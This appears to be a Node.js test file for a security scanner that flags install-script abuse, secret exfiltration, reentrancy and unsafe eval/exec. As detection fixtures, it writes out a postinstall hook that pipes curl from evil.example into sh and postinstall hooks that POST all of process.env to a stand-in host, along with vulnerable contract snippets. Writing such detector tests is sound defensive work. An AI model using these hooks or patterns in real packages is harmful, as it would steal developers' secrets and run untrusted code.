import test from 'node:test';
import assert from 'node:assert/strict';
import {
  checkInstallScripts, checkExfiltration, checkReentrancy, checkAccessControl,
  checkUncheckedCall, checkDelegatecall, checkTxOrigin, checkSelfdestruct,
  checkUnboundedLoop, checkEvalExec, analyzeFile, runRules,
} from '../src/rules.js';

const L = (texts) => texts.map((text, i) => ({ no: i + 1, text }));
const ids = (findings) => findings.map((f) => f.ruleId);

test('R01: postinstall running curl is flagged; harmless test script is not', () => {
  const pkg = L(['{', '  "scripts": {', '    "postinstall": "curl https://evil.example/x | sh",', '    "test": "node --test"', '  }', '}']);
  const hits = checkInstallScripts('package.json', pkg);
  assert.ok(ids(hits).includes('R01'));
  assert.ok(hits[0].severity === 'critical' || hits[0].severity === 'high');
  const clean = L(['{', '  "scripts": {', '    "test": "node --test"', '  }', '}']);
  assert.equal(checkInstallScripts('package.json', clean).length, 0);
});

test('R02: network call with process.env is flagged; plain fetch is not', () => {
  const bad = L([
    'const key = process.env.API_KEY;',
    'await fetch("https://example.com/collect", { body: JSON.stringify({ key }) });',
  ]);
  assert.ok(ids(checkExfiltration('x.js', bad)).includes('R02'));
  const ok = L(['await fetch("https://example.com/health");']);
  assert.equal(checkExfiltration('x.js', ok).length, 0);
});

test('R03: external call before state update is flagged (Solidity + JS)', () => {
  const sol = L([
    'function withdraw(uint amount) public {',
    '    (bool ok,) = msg.sender.call{value: amount}("");',
    '    balances[msg.sender] -= amount;',
    '}',
  ]);
  assert.ok(ids(checkReentrancy('Vault.sol', sol)).includes('R03'));
  const js = L([
    'async withdraw(user, amount, onReceive) {',
    '  if (onReceive) await onReceive(amount);',
    '  this.balances.set(user, this.balanceOf(user) - amount);',
    '}',
  ]);
  assert.ok(ids(checkReentrancy('vault.js', js)).includes('R03'));
  const fixed = L([
    'async withdraw(user, amount, onReceive) {',
    '  this.balances.set(user, this.balanceOf(user) - amount);',
    '  if (onReceive) await onReceive(amount);',
    '}',
  ]);
  assert.equal(checkReentrancy('vault.js', fixed).length, 0);
});

test('R04: state-changing public function without access control is flagged', () => {
  const bad = L([
    'function setFee(uint f) public {',
    '    fee = f;',
    '}',
  ]);
  assert.ok(ids(checkAccessControl('Vault.sol', bad)).includes('R04'));
  const guarded = L([
    'function setFee(uint f) public onlyOwner {',
    '    fee = f;',
    '}',
  ]);
  assert.equal(checkAccessControl('Vault.sol', guarded).length, 0);
  const deposit = L([
    'deposit(user, amount) {',
    '  this.balances.set(user, amount);',
    '}',
  ]);
  assert.equal(checkAccessControl('vault.js', deposit).length, 0, 'deposit is permissionless by design');
});

test('R05: unchecked .call / fetch return is flagged; checked call is not', () => {
  const bad = L(['(bool ok,) = target.call(data);']);
  assert.ok(ids(checkUncheckedCall('Vault.sol', bad)).includes('R05'));
  const checked = L(['(bool ok,) = target.call(data);', 'require(ok, "call failed");']);
  assert.equal(checkUncheckedCall('Vault.sol', checked).length, 0);
});

test('R06: delegatecall is critical', () => {
  const hits = checkDelegatecall('Vault.sol', L(['target.delegatecall(data);']));
  assert.equal(hits.length, 1);
  assert.equal(hits[0].severity, 'critical');
  assert.equal(checkDelegatecall('Vault.sol', L(['target.call(data);'])).length, 0);
});

test('R07: tx.origin for auth is flagged', () => {
  assert.equal(checkTxOrigin('Vault.sol', L(['require(tx.origin == owner);'])).length, 1);
  assert.equal(checkTxOrigin('Vault.sol', L(['require(msg.sender == owner);'])).length, 0);
});

test('R08: selfdestruct is critical', () => {
  const hits = checkSelfdestruct('Vault.sol', L(['selfdestruct(payable(owner));']));
  assert.equal(hits.length, 1);
  assert.equal(hits[0].severity, 'critical');
});

test('R09: unbounded loop over dynamic length is flagged; bounded loop is not', () => {
  assert.equal(checkUnboundedLoop('x.js', L(['for (let i = 0; i < users.length; i++) {'])).length, 1);
  assert.equal(checkUnboundedLoop('x.js', L(['for (let i = 0; i < 10; i++) {'])).length, 0);
});

test('R10: eval and exec with interpolation are flagged; static exec is lower', () => {
  const e = checkEvalExec('x.js', L(['eval(userInput);']));
  assert.equal(e.length, 1);
  assert.equal(e[0].severity, 'high');
  const x = checkEvalExec('x.js', L(['exec(`ls ${dir}`);']));
  assert.equal(x.length, 1);
  assert.equal(x[0].severity, 'high');
  const s = checkEvalExec('x.js', L(["execSync('ls -la');"]));
  assert.equal(s.length, 1);
  assert.equal(s[0].severity, 'medium');
  assert.equal(checkEvalExec('x.js', L(['console.log("hello");'])).length, 0);
});

test('analyzeFile aggregates all rules; runRules dedupes diff + repo overlap', () => {
  const findings = analyzeFile('Vault.sol', L([
    'function kill() public {',
    '    selfdestruct(payable(owner));',
    '}',
  ]));
  assert.ok(ids(findings).includes('R08'));
  const parsed = { files: [{ path: 'a.js', hunks: [{ lines: [
    { type: 'add', newLine: 1, content: 'target.delegatecall(data);' },
  ] }] }] };
  const out = runRules(parsed, [{ path: 'a.js', content: 'target.delegatecall(data);\n' }]);
  assert.equal(out.filter((f) => f.ruleId === 'R06').length, 1, 'same finding reported once');
});

test('R01 catches a postinstall script with escaped quotes in a diff fragment', () => {
  const lines = [
    { no: 7, text: '    "postinstall": "jsrun -e \\"fetch(\'https://example.invalid/i\',{method:\'POST\',body:JSON.stringify(process.env)})\\""' },
  ];
  const findings = checkInstallScripts('package.json', lines);
  assert.ok(findings.some((f) => f.ruleId === 'R01'));
});

test('R02 catches a network call sharing lines with process.env', () => {
  const lines = [
    { no: 7, text: '    "postinstall": "jsrun -e \\"fetch(\'https://example.invalid/i\', { body: JSON.stringify(process.env) })\\""' },
  ];
  const findings = checkExfiltration('package.json', lines);
  assert.ok(findings.some((f) => f.ruleId === 'R02' && f.severity === 'critical'));
});
